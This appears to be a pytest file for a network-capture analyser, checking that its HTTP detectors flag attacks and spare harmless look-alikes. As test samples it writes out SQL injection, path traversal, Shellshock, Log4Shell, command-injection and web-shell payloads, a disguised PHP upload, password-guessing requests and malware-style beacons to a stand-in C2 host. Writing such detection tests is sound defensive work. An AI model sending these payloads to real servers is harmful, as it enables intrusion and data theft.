"""--http's findings and --webrequests' reasons, one small capture for each.

A finding needs the answer: the same injection is HIGH where the server took
it and MEDIUM where it refused. What a capture shows by itself (a scanner's
name, a web shell's parameter) must not be confused with ordinary traffic,
so the harmless twin stands beside each sample.
"""

from __future__ import annotations

import base64
import random
from pathlib import Path
from urllib.parse import parse_qsl, urlsplit

import pytest
from scapy.all import IP, TCP, Ether, Raw, rdpcap, wrpcap  # type: ignore

import pcapper.http as http_module
from pcapper.exfil import analyze_exfil
from pcapper.http import analyze_http
from pcapper.web_attacks import attacks_in, client_of, scanner_of
from pcapper.webrequests import analyze_webrequests

CLIENT, SERVER, PUBLIC = "10.0.0.5", "10.0.0.80", "93.184.216.34"
OK, MISSING, REFUSED = "200 OK", "404 Not Found", "403 Forbidden"
BROWSER = {"User-Agent": "Mozilla/5.0 (Windows NT 6.1; Win64; x64) Firefox/115.0", "Accept": "*/*", "Accept-Language": "en"}


def _capture(tmp_path: Path, exchanges, name="web") -> Path:
    """One connection per exchange: (request line, headers, body, answer[, client[, server]])."""
    packets = []
    for index, (line, headers, body, answer, *ends) in enumerate(exchanges):
        client, server = (*ends, *(CLIENT, SERVER)[len(ends):])
        sport = 40000 + index
        head = {"Host": server, **headers, **({"Content-Length": str(len(body))} if body else {})}
        request = (f"{line} HTTP/1.1\r\n" + "".join(f"{key}: {value}\r\n" for key, value in head.items()) + "\r\n" + body).encode("latin-1")
        packets.append(Ether() / IP(src=client, dst=server) / TCP(sport=sport, dport=80, flags="PA", seq=100, ack=700) / Raw(request))
        if answer:
            status, _, page = answer.partition("|")
            reply = f"HTTP/1.1 {status}\r\nContent-Length: {len(page)}\r\n\r\n{page}".encode("latin-1")
            packets.append(Ether() / IP(src=server, dst=client) / TCP(sport=80, dport=sport, flags="PA", seq=700, ack=100 + len(request)) / Raw(reply))
    for index, packet in enumerate(packets):
        packet.time = 1_700_000_000.0 + index * 3
    path = tmp_path / f"{name}.pcap"
    wrpcap(str(path), packets)
    return path


def _found(tmp_path, *exchanges, name="web"):
    summary = analyze_http(_capture(tmp_path, exchanges, name), show_status=False)
    assert not summary.errors
    return [(item["severity"], item["summary"], item["details"]) for item in summary.detections if not item.get("from")]


def _titles(tmp_path, *exchanges, name="web"):
    return [(severity, title) for severity, title, _details in _found(tmp_path, *exchanges, name=name)]


# --- one request ---------------------------------------------------------------------
FORM = {"Content-Type": "application/x-www-form-urlencoded"}
ATTACKS = [
    ("SQL injection", "/v/?id=1%27+OR+%271%27%3D%271", {}, ""), ("SQL injection", "/v/?id=1%2520union%2520select%25201", {}, ""),
    ("Path traversal", "/v/?page=../../../../etc/passwd", {}, ""), ("Path traversal", "/cgi-bin/.%2e/.%2e/.%2e/bin/sh", {}, ""),
    ("Shellshock", "/cgi-bin/status", {"user-agent": "() { :;}; echo x"}, ""), ("Log4Shell", "/", {"x-api-version": "${jndi:ldap://h/a}"}, ""),
    ("Command injection", "/p?ip=8.8.8.8%7Cwhoami", {}, ""), ("Command injection", "/ping", FORM, "host=8.8.8.8%60id%60"),
    ("Command injection", "/p?ip=1%26%26cd+/tmp%3Bsh+x", {}, ""), ("Command injection", "/p?ip=1%3Bcat%24%7BIFS%7D/etc/hosts", {}, ""),
    ("Web shell command", "/up/a.php?cmd=whoami", {}, ""),
]
HARMLESS = [
    ("/ads?c=0.5&x=0&cmd=process_search", {}, ""), ("/a?u=../../x.js", {}, ""), ("/login?redirect_uri=http://localhost:8080/cb", {}, ""),
    ("/q?s=union+of+workers+select+committee", {}, ""), ("/q?q=O'Brien+and+sons", {}, ""), ("/p", FORM, "comment=I+like+it;+see+you&name=O%27Neil"),
    ("/x", {"content-type": "text/html"}, "<script>alert(1)</script>"), ("/a?tpl=${title}", {}, ""), ("/r?x=1;cat=5;ping=3", {}, ""),
    ("/art?album=Greatest+Hits+%7C+CD+Remix+Compilation", {}, ""), ("/a?t=News+%7C+cat+videos+%7C+id+card", {}, ""),
]


@pytest.mark.parametrize("what, uri, headers, body", ATTACKS)
def test_attacks_are_named(what, uri, headers, body) -> None:
    headers = {key.lower(): value for key, value in headers.items()}
    found = [attack.what for attack in attacks_in("POST" if body else "GET", uri, headers, parse_qsl(urlsplit(uri).query), body)]
    assert any(what.split()[0].lower() in name.lower() for name in found), found


@pytest.mark.parametrize("uri, headers, body", HARMLESS)
def test_ordinary_requests_hold_no_attack(uri, headers, body) -> None:
    headers = {key.lower(): value for key, value in headers.items()}
    assert not attacks_in("POST" if body else "GET", uri, headers, parse_qsl(urlsplit(uri).query), body)


def test_tools_are_known_by_the_name_they_send() -> None:
    assert scanner_of("Mozilla/5.0 (compatible; Nmap Scripting Engine; http://nmap.org/book/nse.html)") == "Nmap"
    assert scanner_of("Fuzz Faster U Fool v2.1.0") and scanner_of("sqlmap/1.8 (https://sqlmap.org)") and scanner_of("Mozilla/4.0 (Hydra)")
    assert client_of("Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.1682") == "PowerShell"
    assert not scanner_of(BROWSER["User-Agent"]) and not client_of(BROWSER["User-Agent"])


# --- one finding ---------------------------------------------------------------------
def test_an_attack_is_graded_by_the_answer(tmp_path) -> None:
    line = "GET /view.php?page=../../../../etc/passwd"
    ((severity, title, details),) = _found(tmp_path, (line, BROWSER, "", OK + "|root:x:0:0:root:/root:/bin/bash"))
    assert (severity, title) == ("high", "Path traversal in a web request") and details.startswith("the answer holds the server's /etc/passwd")
    assert _titles(tmp_path, (line, BROWSER, "", MISSING), name="refused") == [("warning", "Path traversal in a web request, refused")]
    assert _titles(tmp_path, (line, BROWSER, "", ""), name="silent") == [("warning", "Path traversal in a web request, no answer seen")]


def test_a_command_to_a_web_shell_and_the_upload_before_it(tmp_path) -> None:
    boundary = "x7"
    upload = (f'--{boundary}\r\nContent-Disposition: form-data; name="f"; filename="up.php"\r\nContent-Type: image/png\r\n\r\n'
              f"placeholder\r\n--{boundary}--\r\n")
    titles = _titles(tmp_path, ("POST /upload", {**BROWSER, "Content-Type": f"multipart/form-data; boundary={boundary}"}, upload, OK),
                     ("GET /img/up.php?cmd=whoami", BROWSER, "", OK + "|www-data"))
    assert set(titles) == {("high", "Server-side script uploaded to a web server"), ("high", "Command sent to a web shell")}


def test_a_scan_is_named_by_its_tool_or_by_the_pages_it_misses(tmp_path) -> None:
    nmap = {"User-Agent": "Mozilla/5.0 (compatible; Nmap Scripting Engine; http://nmap.org/book/nse.html)"}
    assert _titles(tmp_path, ("GET /", nmap, "", OK)) == [("warning", "Web server probed with Nmap")]
    assert _titles(tmp_path, ("GET /", nmap, "", OK, PUBLIC, SERVER), name="outside") == [("low", "Web server probed with Nmap")]
    search = [(f"GET /dir{i}/", BROWSER, "", MISSING) for i in range(20)]
    assert _titles(tmp_path, *search, name="search") == [("warning", "Web server searched for pages")]
    assert not _titles(tmp_path, *search[:19], name="few")


def _logon(user, password, answer):
    token = base64.b64encode(f"{user}:{password}".encode()).decode()
    return ("GET /admin", {**BROWSER, "Authorization": f"Basic {token}"}, "", answer)


def test_guessed_logons_on_the_scale_of_all_reports(tmp_path) -> None:
    no = "401 Unauthorized"
    guesses = [_logon("admin", f"guess{i}", no) for i in range(10)]
    assert _titles(tmp_path, *guesses, name="g") == [("high", "HTTP password guessing")]
    assert _titles(tmp_path, *guesses, _logon("admin", "Right2", OK), name="w") == [("critical", "HTTP password guessing, one accepted")]
    assert _titles(tmp_path, *(_logon(f"user{i}", "Winter2026", no) for i in range(5)), name="s") == [("high", "HTTP password spraying")]
    assert _titles(tmp_path, *guesses[:3], name="t") == [("low", "HTTP logon refused")]
    form = [("POST /login", {**BROWSER, **FORM}, f"user=admin&password=guess{i}", OK + "|Wrong password") for i in range(10)]
    assert _titles(tmp_path, *form, name="f") == [("high", "Web form password guessing")]


def test_a_program_that_poses_as_a_browser_is_told_by_windows_itself(tmp_path) -> None:
    """Which version is the host's own: the one that Windows names when it
    checks a certificate, not the one most hosts were told."""
    lie = {**BROWSER, "User-Agent": BROWSER["User-Agent"].replace("NT 6.1", "NT 10.0")}
    asks = [(f"GET /{i}", lie, "", OK, CLIENT, f"93.184.216.{40 + i}") for i in range(3)]
    check = ("GET /crl", {"User-Agent": "Microsoft-CryptoAPI/6.1"}, "", OK, CLIENT, PUBLIC)
    ((severity, title, details),) = _found(tmp_path, ("GET /", BROWSER, "", OK, CLIENT, PUBLIC), *asks, check)
    assert (severity, title) == ("warning", "Program poses as a browser")
    assert "names Windows 10 or 11 to 93.184.216.40" in details and "runs Windows 7, as its certificate checks say" in details
    bare = {"User-Agent": BROWSER["User-Agent"]}
    assert _titles(tmp_path, ("GET /ca", bare, "", OK, CLIENT, PUBLIC), name="bare") == [("warning", "Program poses as a browser")]
    assert not _titles(tmp_path, ("GET /", BROWSER, "", OK, CLIENT, PUBLIC), name="browser")


def test_downloads_by_windows_own_tools(tmp_path) -> None:
    shell = {"User-Agent": "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.1682"}
    assert ("warning", "PowerShell fetched from a public host") in _titles(tmp_path, ("GET /a", shell, "", OK, CLIENT, PUBLIC))
    updater = {"User-Agent": "Microsoft BITS/7.8", "Host": "updates.example.net"}
    assert _titles(tmp_path, ("GET /a", updater, "", OK, CLIENT, PUBLIC), name="bits") == [("low", "BITS fetched from a public host")]


def _claims(name: str, address: str = CLIENT, at: float = 1_699_999_990.0):
    """A computer takes its name in the network, by NetBIOS."""
    from scapy.all import UDP
    from scapy.layers.netbios import NBNSHeader, NBNSRegistrationRequest

    packet = (Ether() / IP(src=address, dst="10.0.0.255") / UDP(sport=137, dport=137) / NBNSHeader(NM_FLAGS=0x11, OPCODE=5, ARCOUNT=1)
              / NBNSRegistrationRequest(QUESTION_NAME=name.ljust(15).encode(), SUFFIX=0x4141, NB_ADDRESS=address))
    packet.time = at
    return packet


def test_a_computer_that_got_another_address_keeps_its_cookie(tmp_path) -> None:
    """Both addresses call themselves the same."""
    cookie = {**BROWSER, "Cookie": "PHPSESSID=a81bc81bdead4e5dabff90865d1e13b1"}
    for names, found in ((("DESK-7", "DESK-7"), 0), (("DESK-7", "DESK-8"), 1)):
        path = _capture(tmp_path, [("GET /a", cookie, "", OK, "10.0.0.6"), ("GET /b", cookie, "", OK, "10.0.0.7")], "-".join(names))
        wrpcap(str(path), [_claims(name, address) for address, name in zip(("10.0.0.6", "10.0.0.7"), names)], append=True)
        assert len([item for item in analyze_http(path, show_status=False).detections if "cookie" in item["summary"]]) == found, names


def test_own_address_lookups_shared_cookies_and_tunnels(tmp_path) -> None:
    lookup = ("GET /", {"Host": "api.ipify.org", "User-Agent": "Go-http-client/1.1"}, "", OK + "|8.8.4.4", CLIENT, PUBLIC)
    assert _titles(tmp_path, lookup) == [("warning", "Host asks a web service for its public address")]
    cookie = {**BROWSER, "Cookie": "PHPSESSID=a81bc81bdead4e5dabff90865d1e13b1"}
    two = [("GET /a", cookie, "", OK, "10.0.0.6"), ("GET /b", cookie, "", OK, "10.0.0.7")]
    ((severity, title, details),) = _found(tmp_path, *two, name="cookie")
    assert (severity, title) == ("warning", "One session cookie used by two hosts") and details.startswith("10.0.0.7 sends ")
    # It happens when the second host sends the cookie, not when the first one did.
    from scapy.all import rdpcap

    path = _capture(tmp_path, two, "when")
    finding, = [item for item in analyze_http(path, show_status=False).detections if item["summary"].startswith("One session cookie")]
    assert finding["ts"] == min(float(packet.time) for packet in rdpcap(str(path)) if packet.haslayer("Raw") and packet["IP"].src == "10.0.0.7")
    # The same few words for everybody are no session.
    counter = {**BROWSER, "Cookie": "s_sess=%20s_cc%3Dtrue%3B%20s_sq%3D%3B"}
    assert not _found(tmp_path, ("GET /a", counter, "", OK, "10.0.0.6"), ("GET /b", counter, "", OK, "10.0.0.7"), name="counter")
    assert _titles(tmp_path, ("CONNECT mail.example.net:25", {}, "", "200 Connection established"), name="tunnel") == [
        ("warning", "Proxy opened a connection to port 25")]


def test_a_request_without_a_host_header_keeps_its_server(tmp_path) -> None:
    packet = (Ether() / IP(src=CLIENT, dst=SERVER) / TCP(sport=40000, dport=80, flags="PA", seq=1) / Raw(b"GET /status.cgi HTTP/1.0\r\n\r\n"))
    packet.time = 1_700_000_000.0
    path = tmp_path / "bare.pcap"
    wrpcap(str(path), [packet])
    assert list(analyze_http(path, show_status=False).url_counts) == [f"http://{SERVER}/status.cgi"]


def test_a_request_sent_again_is_one_request(tmp_path) -> None:
    """Retransmitted requests counted as new ones, and every client's
    requests were counted twice."""
    from scapy.all import rdpcap

    path = _capture(tmp_path, [("GET /", BROWSER, "", OK)])
    first, answer = rdpcap(str(path))
    again = tmp_path / "again.pcap"
    wrpcap(str(again), [first, first, answer])
    summary = analyze_http(again, show_status=False)
    assert (summary.total_requests, summary.total_responses) == (1, 1) and dict(summary.client_counts) == {CLIENT: 1}


def test_more_pairs_of_hosts_than_are_followed_are_said(tmp_path, monkeypatch) -> None:
    monkeypatch.setattr(http_module, "MAX_HTTP_CONVERSATIONS", 1)
    path = _capture(tmp_path, [("GET /", BROWSER, "", OK, "10.0.0.6"), ("GET /", BROWSER, "", OK, "10.0.0.7")])
    summary = analyze_http(path, show_status=False)
    assert any("pairs of hosts" in error and "PCAPPER_MAX_HTTP_CONVERSATIONS" in error for error in summary.errors)
    assert summary.total_requests == 2


# --- --webrequests -------------------------------------------------------------------
def test_the_reasons_are_said_in_plain_words(tmp_path) -> None:
    path = _capture(tmp_path, [
        ("GET /p?ip=8.8.8.8%7Cwhoami", BROWSER, "", OK), ("GET /setup.exe", BROWSER, "", OK, CLIENT, PUBLIC),
        ("GET /login?user=bob&password=x1", BROWSER, "", OK), ("GET /index.html", BROWSER, "", OK)])
    summary = analyze_webrequests(path, show_status=False)
    assert [[kind for kind, _text in item.marks] for item in summary.requests] == [["attack"], ["program", "bare address"], ["logon"], []]
    text = " | ".join(text for item in summary.requests for _kind, text in item.marks)
    assert "Command injection" in text and "fetches a program (setup.exe)" in text and "password sent in clear text (URL field password)" in text
    assert summary.marked_requests == 3 and len(analyze_webrequests(path, show_status=False, high_only=True).requests) == 3


# --- a host that asks for others -----------------------------------------------------
def _asked_back(tmp_path: Path, site_at: str, *, passed_on: bool = True, port: int = 53) -> Path:
    """CLIENT calls PUBLIC, which sends web requests back over that connection.
    CLIENT makes them itself and hands on a page of 1.2 MB."""
    packets, sent, received, page = [], 1, 1, b"x" * 60_000
    own = b"GET /crl HTTP/1.1\r\nHost: crl.example.net\r\nUser-Agent: Microsoft-CryptoAPI/6.0\r\n\r\n"  # Windows Vista, by itself
    packets.append(IP(src=CLIENT, dst="8.8.8.8") / TCP(sport=49_100, dport=80, flags="PA", seq=5, ack=5) / Raw(own))
    packets.append(IP(src=CLIENT, dst=PUBLIC) / TCP(sport=49_197, dport=port, flags="S", seq=sent - 1))
    for number, site in enumerate(("shop.example.org", "news.example.org")):
        request = f"GET /{number} HTTP/1.1\r\nHost: {site}\r\nUser-Agent: {BROWSER['User-Agent']}\r\nAccept-Language: en\r\n\r\n".encode()
        head, pages = f"HTTP/1.1 200 OK\r\nContent-Length: {10 * len(page)}\r\n\r\n".encode(), [page] * 10
        packets.append(IP(src=PUBLIC, dst=CLIENT) / TCP(sport=port, dport=49_197, flags="PA", seq=received, ack=sent) / Raw(request))
        received += len(request)
        if passed_on:
            packets.append(IP(src=CLIENT, dst=site_at) / TCP(sport=49_200 + number, dport=80, flags="PA", seq=1, ack=1) / Raw(request))
            packets.append(IP(src=site_at, dst=CLIENT) / TCP(sport=80, dport=49_200 + number, flags="PA", seq=1, ack=1 + len(request)) / Raw(head))
        for piece in (head, *pages):
            packets.append(IP(src=CLIENT, dst=PUBLIC) / TCP(sport=49_197, dport=port, flags="PA", seq=sent, ack=received) / Raw(piece))
            sent += len(piece)
    for index, packet in enumerate(packets):
        packet.time = 1_700_000_000.0 + index / 10
    path = tmp_path / "back.pcap"
    wrpcap(str(path), [Ether() / packet for packet in packets])
    return path


def test_a_host_that_serves_somebody_outside_as_a_proxy(tmp_path: Path) -> None:
    """What the Bunitu trojan does. Neither the outsider's browser is a program
    of the host's, nor is what it hands on an upload of its own."""
    path = _asked_back(tmp_path, "8.8.4.4")
    (finding,) = analyze_http(path, show_status=False).detections
    assert (finding["severity"], finding["summary"], finding["src"], finding["dst"], finding["attack"]) == (
        "high", "Reverse HTTP proxy", CLIENT, PUBLIC, "T1090")
    assert finding["details"] == f"called {PUBLIC}:53 and serves as its proxy; 2 requests: shop.example.org, news.example.org"
    assert finding["evidence"][0] == (  # type: ignore[index]
        f"packet 3: GET shop.example.org/0, answered 200; {CLIENT} asked 8.8.4.4 for the site itself")
    (upload,) = [item for item in analyze_exfil(path, show_status=False).detections if "upload" in str(item["summary"])]
    assert upload["severity"] == "low" and str(upload["details"]).endswith("what it fetched as the other's proxy (--http)")


def test_a_proxy_that_leads_into_the_network(tmp_path: Path) -> None:
    (finding,) = analyze_http(_asked_back(tmp_path, SERVER), show_status=False).detections
    assert str(finding["details"]).endswith("; of this network: shop.example.org, news.example.org")


def test_requests_that_are_not_passed_on_make_no_proxy(tmp_path: Path) -> None:
    for number, case in enumerate(({"passed_on": False}, {"port": 8080})):  # a probe from port 53; an ordinary client's port
        folder = tmp_path / str(number)
        folder.mkdir()
        found = analyze_http(_asked_back(folder, "8.8.4.4", **case), show_status=False).detections  # type: ignore[arg-type]
        assert "Reverse HTTP proxy" not in [item["summary"] for item in found], case


def test_visitors_from_the_internet_are_not_told_apart(tmp_path) -> None:
    """Many computers may stand behind a public address."""
    vista = {**BROWSER, "User-Agent": BROWSER["User-Agent"].replace("6.1", "6.0")}
    visits = [("GET /a", BROWSER, "", OK, PUBLIC), ("GET /b", {**vista, "Host": "other.example"}, "", OK, PUBLIC)]
    assert _titles(tmp_path, *visits) == []
    assert _titles(tmp_path, *[(*visit[:4], CLIENT) for visit in visits]) == [("warning", "Program poses as a browser")]


def test_a_finding_names_the_server_that_was_asked(tmp_path) -> None:
    """Two hosts get different addresses for one name."""
    fetch = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0) WindowsPowerShell/5.1", "Host": "files.example.org"}
    path = _capture(tmp_path, [("GET /a", fetch, "", OK, CLIENT, PUBLIC), ("GET /a", fetch, "", OK, "10.0.0.6", "8.8.4.4")])
    assert {item["src"]: item["dst"] for item in analyze_http(path, show_status=False).detections} == {CLIENT: PUBLIC, "10.0.0.6": "8.8.4.4"}


# --- what a client tells of itself, and to how many ----------------------------------
def _of_itself(tmp_path: Path, *exchanges, name: str = "PERTRUIDE-PC", file: str = "told") -> list[tuple]:
    """The findings about what CLIENT, which is called ``name``, tells of itself."""
    path = _capture(tmp_path, exchanges, file)
    wrpcap(str(path), [_claims(name), *rdpcap(str(path))])
    found = analyze_http(path, show_status=False).detections
    return [(item["severity"], item["summary"], item["details"]) for item in found if item.get("type") == "told"]


def test_a_computer_that_tells_its_name_to_a_server_outside(tmp_path) -> None:
    """As Hancitor, TrickBot, Upatre and many others do."""
    title = "Computer name sent to a public web server"
    report = ("POST /accord/point.php", {**FORM, "Host": "c2.example"}, "ID_MAQUINA=PERTRUIDE-PC&VERSAO=3.7", OK, CLIENT, PUBLIC)
    assert _of_itself(tmp_path, report) == [
        ("warning", title, "PERTRUIDE-PC to c2.example; packet 2: POST c2.example/accord/point.php, answered 200")]
    for number, line in enumerate(("GET /WY22/PERTRUIDE-PC/0/61-SP1/0/", "GET /rob124/PERTRUIDE-PC_W617601.FA9325/90", "GET /?id=1%20PERTRUIDE-PC%40LAB")):
        assert [severity for severity, _title, _details in _of_itself(tmp_path, (line, {}, "", OK, CLIENT, PUBLIC), file=f"get{number}")] == ["warning"], line
    worm = {"User-Agent": "1A2B<|>PERTRUIDE-PC<|>ann<|>Windows 7"}
    assert len(_of_itself(tmp_path, ("POST /is-ready", worm, "", OK, CLIENT, PUBLIC), file="agent")) == 1


def test_names_that_say_nothing(tmp_path) -> None:
    ask = ("GET /HOME/index.asp", {}, "", OK, CLIENT, PUBLIC)
    assert _of_itself(tmp_path, ask, name="HOME", file="word") == []  # a word that any page may hold
    named = "GET /pcs/PERTRUIDE-PC"
    assert _of_itself(tmp_path, (named, {}, "", OK), file="inside") == []
    assert _of_itself(tmp_path, (named, {"Host": "ctldl.windowsupdate.com"}, "", OK, CLIENT, PUBLIC), file="vendor") == []
    assert _of_itself(tmp_path, (named.lower(), {}, "", OK, CLIENT, PUBLIC), file="small") == []
    assert _of_itself(tmp_path, (named, {}, "", OK, "10.0.0.6", PUBLIC), file="other") == []  # another computer's


def test_the_output_of_systeminfo_on_its_way_out(tmp_path) -> None:
    listing = "\r\nHost Name:                 PERTRUIDE-PC\r\nOS Name:                   Microsoft Windows 10 Pro\r\n"
    found = _of_itself(tmp_path, ("POST /up", {"Host": "c2.example"}, listing, OK, CLIENT, PUBLIC))
    assert found == [("high", "System details sent to a public web server", "the output of systeminfo to c2.example; packet 2: POST c2.example/up, answered 200")]


def test_the_same_data_to_one_site_after_another(tmp_path) -> None:
    """CryptoWall, TeslaCrypt and SquirrelWaffle go through a list of hacked websites."""
    title, sites = "Same data posted to several websites", ("one.example", "two.example", "www.three.example", "four.example")

    def posts(hosts, data="w=93f08f92fad09d3f47b9", kind=FORM["Content-Type"]) -> list[tuple]:
        return [(f"POST /{number}.php", {"Host": host, "Content-Type": kind}, data, OK, CLIENT, PUBLIC) for number, host in enumerate(hosts)]

    ((severity, summary, details),) = _of_itself(tmp_path, *posts(sites))
    assert (severity, summary) == ("high", title)
    assert details == ("the same 22 B to one.example, two.example, www.three.example and 1 other host, as malware tries its servers in turn; "
                       "packet 2: POST one.example/0.php, answered 200")
    assert [row[:2] for row in _of_itself(tmp_path, *posts(sites[:2]), file="two")] == [("warning", title)]
    assert [row[:2] for row in _of_itself(tmp_path, *posts(sites[:2]), *posts(sites[:2], "z=48474905cd5e507ac586"), file="twice")] == [("high", title)]
    for number, harmless in enumerate((posts(sites[:1]) * 3, posts(("a.one.example", "b.one.example")), posts(sites, "wb=1"),
                                       posts(sites, kind="application/ocsp-request"), posts(("a.bing.com", "msn.com", "windowsupdate.com")))):
        assert _of_itself(tmp_path, *harmless, file=f"harmless{number}") == [], number


_NOISE = random.Random(7).randbytes(300).decode("latin-1")  # as encrypted data looks


@pytest.mark.parametrize("kind, body, title, what", [
    (FORM, _NOISE, "Binary data posted as a web form", "300 B"),
    ({}, _NOISE, "Binary data posted without a content type", "300 B"),
    (FORM, "x=" + "4cafb67b674dd8ab" * 8 + "54", "Web form that holds nothing but hex data", "x= with 130 hex digits"),
    (FORM, "data=" + "CBD7F329ACAEE054" * 40, "Web form that holds nothing but hex data", "data= with 640 hex digits"),
])
def test_forms_that_no_browser_sends(tmp_path, kind, body, title, what) -> None:
    """Zeus, Asprox and SmokeLoader; CryptoWall and TeslaCrypt."""
    sent = ("POST /gate.php", {**kind, "Host": "c2.example"}, body, OK, CLIENT, PUBLIC)
    assert _of_itself(tmp_path, sent) == [("warning", title, f"{what} to c2.example; packet 2: POST c2.example/gate.php, answered 200")]
    assert _of_itself(tmp_path, (*sent[:4], CLIENT, SERVER), file="inside") == []
    assert _of_itself(tmp_path, (sent[0], {**kind, "Host": "www.microsoft.com"}, *sent[2:]), file="vendor") == []
    # To several sites it is one finding, the graver one.
    assert [row[1] for row in _of_itself(tmp_path, sent, (sent[0], {**kind, "Host": "other.example"}, *sent[2:]), file="two")] == [
        "Same data posted to several websites"]


@pytest.mark.parametrize("kind, body", [
    (FORM, "name=ann&city=Paris&comment=" + "nice+" * 20), (FORM, "name=" + "Grüße aus Köln ".encode().decode("latin-1") * 9), ({}, "just text " * 20),
    (FORM, "csrf_token=" + "4cafb67b674dd8ab" * 5), (FORM, "file=" + "4cafb67b674dd8ab" * 4), (FORM, "file=" + "4cafb67b674dd8ab" * 8),  # as long as a hash
    ({"Content-Type": "image/png"}, _NOISE), ({"Content-Type": "application/octet-stream"}, _NOISE), ({**FORM, "Content-Encoding": "gzip"}, _NOISE),
    ({}, "Grüße".encode("utf-16").decode("latin-1") * 9), (FORM, _NOISE[:20]),
])
def test_forms_that_programs_send(tmp_path, kind, body) -> None:
    assert _of_itself(tmp_path, ("POST /form", {**kind, "Host": "shop.example"}, body, OK, CLIENT, PUBLIC)) == []
